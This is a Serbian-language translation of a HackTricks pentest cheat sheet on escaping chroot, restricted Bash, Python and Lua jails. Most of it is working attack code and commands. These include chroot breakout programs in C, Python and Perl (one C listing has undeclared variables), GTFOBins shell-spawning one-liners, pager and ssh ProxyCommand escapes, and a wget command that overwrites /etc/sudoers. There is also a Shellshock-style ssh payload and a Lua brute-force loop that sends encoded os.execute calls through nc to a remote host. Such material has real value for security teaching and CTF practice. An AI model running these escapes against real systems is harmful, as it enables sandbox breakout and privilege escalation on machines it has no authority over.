# <span class="translation-source-anchor" id="izlazak-iz-jail-ova"></span><span class="translation-source-anchor" id="escaping-from-jails"></span>Bekstvo iz zatvora

{{#include ../../banners/hacktricks-training.md}}

## **GTFOBins**

**Pretraži u** [**https://gtfobins.github.io/**](https://gtfobins.github.io) **ako možeš da izvršiš bilo koju binarnu datoteku sa svojstvom „Shell“**

## <span class="translation-source-anchor" id="izlasci-iz-chroot-a"></span><span class="translation-source-anchor" id="chroot-escapes"></span>Izlazak iz chroot okruženja

Sa [Vikipedije](https://en.wikipedia.org/wiki/Chroot#Limitations): Mehanizam chroot **nije namenjen odbrani** od namernog narušavanja od strane **privilegovanih** (**root**) **korisnika**. Na većini sistema, chroot konteksti se ne mogu pravilno ugnježdavati, a programi pokrenuti u chroot okruženju **sa dovoljnim privilegijama mogu da izvrše drugi chroot i izađu iz njega**.\
Obično to znači da, da biste izašli, morate biti root unutar chroot okruženja.<sup>[[4]](#references)</sup>

> [!TIP]
> Alat **napravljen** [**chw00t**](https://github.com/earthquake/chw00t) je za zloupotrebu sledećih scenarija i bekstvo iz `chroot` okruženja.<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="root--cwd"></span>Root + radni direktorijum

> [!WARNING]
> Ako ste **root** unutar chroot okruženja, **možete izaći** tako što ćete napraviti **drugo chroot okruženje**. To je zato što dva chroot okruženja ne mogu koegzistirati (u Linuxu), pa ako napravite fasciklu, a zatim **napravite novo chroot okruženje** u toj novoj fascikli dok ste **izvan nje**, sada ćete biti **izvan novog chroot okruženja** i zato ćete biti u FS-u.
>
> Do ovoga dolazi zato što chroot obično NE premešta vaš radni direktorijum u naznačeni direktorijum, pa možete napraviti chroot, a ipak biti izvan njega.<sup>[[4]](#references)[[5]](#references)</sup>

Obično nećete naći binarnu datoteku `chroot` unutar chroot okruženja, ali **možete da kompajlirate, otpremite i izvršite** binarnu datoteku:

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("chroot-dir", 0755);
    chroot("chroot-dir");
    for(int i = 0; i < 1000; i++) {
        chdir("..");
    }
    chroot(".");
    system("/bin/bash");
}
```

</details>

<details>

<summary>Python</summary>

```python
#!/usr/bin/python
import os
os.mkdir("chroot-dir")
os.chroot("chroot-dir")
for i in range(1000):
    os.chdir("..")
os.chroot(".")
os.system("/bin/bash")
```

</details>

<details>

<summary>Perl</summary>

```perl
#!/usr/bin/perl
mkdir "chroot-dir";
chroot "chroot-dir";
foreach my $i (0..1000) {
    chdir ".."
}
chroot ".";
system("/bin/bash");
```

</details>

### <span class="translation-source-anchor" id="root--saved-fd"></span>Root + sačuvani FD

> [!WARNING]
> Ovo je slično prethodnom slučaju, ali ovde **napadač čuva deskriptor datoteke za trenutni direktorijum** , a zatim **pravi chroot u novoj fascikli**. Na kraju, pošto ima **pristup** tom **FD-u** **izvan** chroot okruženja, pristupa mu i **izlazi**.<sup>[[4]](#references)[[5]](#references)</sup>

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("tmpdir", 0755);
    dir_fd = open(".", O_RDONLY);
    if(chroot("tmpdir")){
        perror("chroot");
    }
    fchdir(dir_fd);
    close(dir_fd);
    for(x = 0; x < 1000; x++) chdir("..");
    chroot(".");
}
```

</details>

### <span class="translation-source-anchor" id="root--fork--uds-unix-domain-sockets"></span>Root + fork + UDS (Unix domenske utičnice)

> [!WARNING]
> FD može da se prosledi preko Unix domenskih utičnica, dakle:
>
> - Kreirajte podređeni proces (fork)
> - Kreirajte UDS da bi roditelj i podređeni proces mogli da komuniciraju
> - Pokrenite chroot u podređenom procesu u drugom direktorijumu
> - U nadređenom procesu napravite FD direktorijuma koji se nalazi izvan chroot okruženja novog podređenog procesa
> - Prosledite taj FD podređenom procesu preko UDS-a
> - Podređeni proces menja direktorijum na taj FD i, pošto se nalazi izvan njegovog chroot okruženja, izlazi iz izolovanog okruženja.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="root--mount"></span>Root + montiranje

> [!WARNING]
>
> - Montiranje korenskog uređaja (/) u direktorijum unutar chroot okruženja
> - Prelazak u taj direktorijum pomoću chroot-a
>
> Ovo je moguće u Linuxu.<sup>[[5]](#references)</sup>

### Root + /proc

> [!WARNING]
>
> - Montirajte procfs u direktorijum unutar chroot okruženja (ako već nije montiran)
> - Potražite PID koji ima drugačiji unos za root/cwd, na primer: /proc/1/root
> - Pređite u taj unos pomoću chroot-a.<sup>[[4]](#references)[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="root--fork"></span>Root(?) + Форк

> [!WARNING]
>
> - Napravite fork (podređeni proces), pređite pomoću chroot-a u drugi direktorijum dublje u FS i postavite ga kao tekući direktorijum
> - Iz nadređenog procesa premestite direktorijum u kom se nalazi podređeni proces u direktorijum koji je prethodni u odnosu na chroot okruženje podređenog procesa
> - Taj podređeni proces će se naći izvan chroot okruženja.<sup>[[5]](#references)</sup>

### ptrace

> [!WARNING]
>
> - Da li proces može da se prikači pomoću `ptrace` zavisi od akreditiva, mogućnosti i omogućenih bezbednosnih modula kao što je Yama; zato sistemska politika može da ograniči otklanjanje grešaka za procese istog korisnika.<sup>[[8]](#references)</sup>
> - Ako je priključivanje dozvoljeno, možete pomoću ptrace-a pristupiti procesu i izvršiti shellcode unutar njega ([pogledajte ovaj primer](../interesting-files-permissions/linux-capabilities.md#cap_sys_ptrace)).<sup>[[5]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="bash-jails"></span>Bash zatvorena okruženja

### <span class="translation-source-anchor" id="enumeration"></span>Enumeracija

Pribavite informacije o zatvorenom okruženju:

```bash
echo $0
echo $SHELL
echo $PATH
env
export
pwd
set -o
compgen -c | sort -u
enable -a
type -a bash sh rbash ssh vi vim less more man awk find tar zip git scp script 2>/dev/null
```

### <span class="translation-source-anchor" id="izmena-path-a"></span><span class="translation-source-anchor" id="modify-path"></span>Izmenite PATH

Proverite da li možete da izmenite promenljivu okruženja PATH.<sup>[[2]](#references)</sup>

```bash
echo $PATH #See the path of the executables that you can use
PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin #Try to change the path
echo /home/* #List directory
```

### <span class="translation-source-anchor" id="korišćenje-vim-a"></span><span class="translation-source-anchor" id="using-vim"></span>Korišćenje Vima

Ako je Vim dostupan, podesite njegovu opciju `shell` na ljusku koju možete da pokrenete i pozovite `:shell`.<sup>[[10]](#references)</sup>

```bash
:set shell=/bin/sh
:shell
```

### <span class="translation-source-anchor" id="pagers-i-help-viewer-i"></span><span class="translation-source-anchor" id="pagers-and-help-viewers"></span>Pejdžeri i pregledači pomoći

U mnogim ograničenim okruženjima i dalje su dostupni **pejdžeri** ili **pregledači pomoći** . Njih je obično lakše zloupotrebiti nego pokušavati da ponovo podesite `PATH`.

```bash
less /etc/hosts
!/bin/sh

man man
!/bin/sh

man '-H/bin/sh #' man
```

Ako je `git` dostupan, njegova opcija `--paginate` šalje izlaz u `less` ili `$PAGER`, što je korisno kada je dostupan način za izlazak iz pejdžera.<sup>[[9]](#references)</sup>

```bash
PAGER='/bin/sh -c "exec sh 0<&1"' git -p help
# Or: git help config
# Then inside the pager: !/bin/sh
```

### <span class="translation-source-anchor" id="najčešći-gtfobins-one-lineri"></span><span class="translation-source-anchor" id="common-gtfobins-one-liners"></span>Uobičajene GTFOBins jednolinijske komande

Kada utvrdite koji su binarni fajlovi dostupni, prvo isprobajte očigledne načine za pokretanje ljuske:

```bash
awk 'BEGIN {system("/bin/sh")}'
find . -exec /bin/sh \; -quit
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
zip /tmp/zip.zip /etc/hosts -T --unzip-command='sh -c /bin/sh'
script /dev/null -c bash
ssh localhost /bin/sh
```

Ako možete samo da **ubacujete argumente** u dozvoljenu komandu (umesto da je slobodno pokrećete), proverite i **GTFOArgs**.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="create-script"></span>Kreiranje skripte

Proverite da li možete da napravite izvršnu datoteku čiji je sadržaj _/bin/bash_

```bash
red /bin/bash
> w wx/path #Write /bin/bash in a writable and executable path
```

### <span class="translation-source-anchor" id="get-bash-from-ssh"></span>Dobijanje Bash-a preko SSH-a

Ako pristupate preko SSH-a, često možete zatražiti od servera da pokrene **drugi program** umesto ograničene ljuske za prijavljivanje.<sup>[[14]](#references)</sup>

```bash
ssh -t user@<IP> bash # Get directly an interactive shell
ssh user@<IP> -t "/bin/sh"
ssh user@<IP> -t "bash --noprofile -i"
ssh user@<IP> -t "() { :; }; sh -i "
```

Ako je `ssh` jedan od retkih lokalno dozvoljenih binarnih fajlova, imajte na umu da se i on može zloupotrebiti kao **GTFOBin**; njegove opcije `LocalCommand` i `ProxyCommand` pokreću lokalno konfigurisane pomoćne komande.<sup>[[14]](#references)[[15]](#references)</sup>

```bash
ssh localhost /bin/sh
ssh -o PermitLocalCommand=yes -o LocalCommand=/bin/sh localhost
ssh -o ProxyCommand=';/bin/sh 0<&2 1>&2' x
```

### <span class="translation-source-anchor" id="declare"></span>Deklarisanje

U Bash-u, nameref preusmerava dodeljivanje vrednosti na drugu promenljivu, dok dodavanje elementa u `BASH_CMDS` dodaje tu komandu u Bash-ovu internu heš tabelu komandi.<sup>[[11]](#references)[[12]](#references)</sup>

```bash
declare -n PATH; export PATH=/bin;bash -i

BASH_CMDS[shell]=/bin/bash;shell -i
```

### Wget

Wget-ova opcija `-O` upisuje preuzeti sadržaj u navedenu izlaznu datoteku; ako je ta putanja upisiva, njome se može prepisati datoteka kao što je `/etc/sudoers`.<sup>[[13]](#references)</sup>

```bash
wget http://127.0.0.1:8080/sudoers -O /etc/sudoers
```

### <span class="translation-source-anchor" id="ograničeni-shell-wrapperi-git-shell-rssh-lshell"></span><span class="translation-source-anchor" id="restricted-shell-wrappers-git-shell-rssh-lshell"></span>Omotači ograničene ljuske (`git-shell`, `rssh`, `lshell`)

U nekim okruženjima ne ulazite u običan `rbash`, već u **omotače** kao što su `git-shell`, `rssh` ili `lshell`:

- `git-shell` prihvata samo Git komande na serverskoj strani, kao i sve što se nalazi u direktorijumu `~/git-shell-commands/`. Ako taj direktorijum postoji, pokrenite `help` da biste izlistali dozvoljene prilagođene radnje. Ako možete da **upisujete** u njega, svaka izvršna datoteka smeštena u tom direktorijumu postaje dostupna.<sup>[[3]](#references)</sup>
- `rssh` / `lshell` obično dozvoljavaju samo operacije sa `scp`, `sftp`, `rsync` ili Git-om. U tim slučajevima prvo se usredsredite na **mogućnosti upisivanja datoteka** : otpremite `authorized_keys`, datoteku za pokretanje ljuske ili pomoćnu skriptu na lokaciju u koju može da se upisuje, a zatim se ponovo povežite pomoću `ssh -t ...`.
- Ako omotač samo filtrira komandnu liniju, izlistajte dostupne binarne fajlove, pa se vratite na **GTFOBins / GTFOArgs**.

### <span class="translation-source-anchor" id="ostale-tehnike"></span><span class="translation-source-anchor" id="other-tricks"></span>Ostali trikovi

Такође погледајте:

- [**Fireshell Security — технике заобилажења ограничења Linux љуске**](https://fireshellsecurity.team/restricted-linux-shell-escaping-techniques/)
- [**SANS — заобилажење ограничења Linux љуски**](https://www.sans.org/blog/escaping-restricted-linux-shells)
- [**GTFOBins**](https://gtfobins.org/)
- [**GTFOArgs**](https://gtfoargs.github.io/)

**Занимљива би могла бити и страница:**

{{#ref}}
../linux-basics/bypass-linux-restrictions/
{{#endref}}

## <span class="translation-source-anchor" id="python-jails"></span>Python затвори

Трикови за излазак из Python затвора налазе се на следећој страници:


{{#ref}}
../../generic-methodologies-and-resources/python/bypass-python-sandboxes/
{{#endref}}

## <span class="translation-source-anchor" id="lua-jails"></span>Lua затвори

На овој страници можете пронаћи глобалне функције којима имате приступ унутар Lua-е: [https://www.gammon.com.au/scripts/doc.php?general=lua_base](https://www.gammon.com.au/scripts/doc.php?general=lua_base).<sup>[[16]](#references)</sup>

Стандардне функције `load`, `string.char` и `os.execute` могу да направе и покрену овај исечак кода када су доступне.<sup>[[16]](#references)</sup>

```bash
load(string.char(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))()
```

Функција из табеле се такође може преузети помоћу `rawget`, уместо синтаксе са тачком.<sup>[[16]](#references)</sup>

```bash
print(string.char(0x41, 0x42))
print(rawget(string, "char")(0x41, 0x42))
```

Користите `pairs` за набрајање табеле библиотеке.<sup>[[16]](#references)</sup>

```bash
for k,v in pairs(string) do print(k,v) end
```

Редослед којим `pairs` набраја индексе табеле није унапред одређен, зато немојте рачунати на то да ће се одређена функција појавити прва. Ако треба да извршите једну одређену функцију, можете применити напад грубом силом тако што ћете учитати различита Lua окружења и позвати прву функцију библиотеке.<sup>[[16]](#references)</sup>

```bash
#In this scenario you could BF the victim that is generating a new lua environment
#for every interaction with the following line and when you are lucky
#the char function is going to be executed
for k,chr in pairs(string) do print(chr(0x6f,0x73,0x2e,0x65,0x78)) end

#This attack from a CTF can be used to try to chain the function execute from "os" library
#and "char" from string library, and the use both to execute a command
for i in seq 1000; do echo "for k1,chr in pairs(string) do for k2,exec in pairs(os) do print(k1,k2) print(exec(chr(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))) break end break end" | nc 10.10.10.10 10006 | grep -A5 "Code: char"; done
```

**Отварање интерактивне Lua љуске**: Ако сте у ограниченој Lua љусци, можете отворити нову Lua љуску (и надати се да је неограничена) позивом `debug.debug()`, који покреће интерактивни режим.<sup>[[16]](#references)</sup>

```bash
debug.debug()
```

## <span class="translation-source-anchor" id="литература"></span><span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Chw00t: Како изаћи из различитих решења заснованих на chroot-у (Bucsay Balazs, предавање и слајдови на DeepSec-у)](https://www.youtube.com/watch?v=UO618TeyCWo)
- [2] [Референтни приручник за GNU Bash — ограничена љуска](https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html)
- [3] [git-shell – Git Documentation](https://git-scm.com/docs/git-shell)
- [4] [chroot(2) — страница приручника за Linux](https://man7.org/linux/man-pages/man2/chroot.2.html)
- [5] [chw00t — алатка за излазак из chroot-а](https://github.com/earthquake/chw00t)
- [6] [unix(7) — страница приручника за Linux](https://man7.org/linux/man-pages/man7/unix.7.html)
- [7] [proc_pid_root(5) — страница приручника за Linux](https://man7.org/linux/man-pages/man5/proc_pid_root.5.html)
- [8] [ptrace(2) — страница приручника за Linux](https://man7.org/linux/man-pages/man2/ptrace.2.html)
- [9] [git – Git Documentation](https://git-scm.com/docs/git)
- [10] [:shell — документација за Vim](https://vimhelp.org/various.txt.html#%3Ashell)
- [11] [Уграђене команде Bash-а – референтни приручник за GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Builtins.html)
- [12] [Променљиве Bash-а – референтни приручник за GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [13] [Приручник за GNU Wget](https://www.gnu.org/software/wget/manual/wget.html)
- [14] [ssh(1) – приручник за OpenBSD](https://man.openbsd.org/ssh)
- [15] [ssh_config(5) – приручник за OpenBSD](https://man.openbsd.org/ssh_config)
- [16] [Референтни приручник за Lua 5.4](https://www.lua.org/manual/5.4/manual.html)
- [17] [GTFOArgs: листа вектора експлоатације убризгавањем аргумената](https://gtfoargs.github.io/)

{{#include ../../banners/hacktricks-training.md}}
